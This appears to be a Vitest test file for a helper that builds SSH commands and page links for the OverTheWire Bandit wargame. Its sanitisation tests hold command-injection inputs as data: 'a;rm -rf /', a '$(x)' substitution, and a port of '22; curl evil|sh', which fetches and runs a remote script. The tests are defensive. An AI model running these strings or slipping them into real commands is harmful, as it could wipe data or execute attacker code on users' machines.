import { describe, expect, it } from "vitest";
import { banditUrl, sshCommand } from "./levels";

describe("sshCommand", () => {
  it("adds -p only for non-default ports", () => {
    expect(sshCommand("bandit0", "bandit.labs.overthewire.org", 2220)).toBe(
      "ssh bandit0@bandit.labs.overthewire.org -p 2220",
    );
    expect(sshCommand("root", "example.com", 22)).toBe("ssh root@example.com");
  });

  it("strips shell metacharacters from user and host", () => {
    expect(sshCommand("a;rm -rf /", "h$(x).com", 22)).toBe("ssh arm-rf@hx.com");
  });
});

describe("banditUrl", () => {
  it("points level N at the page for reaching level N+1", () => {
    expect(banditUrl(0)).toBe("https://overthewire.org/wargames/bandit/bandit1.html");
  });
});

describe("sshCommand port check", () => {
  it("throws on a port that is not a whole number in range", () => {
    expect(() => sshCommand("a", "b", "22; curl evil|sh" as unknown as number)).toThrow();
    expect(() => sshCommand("a", "b", 70000)).toThrow();
  });
});
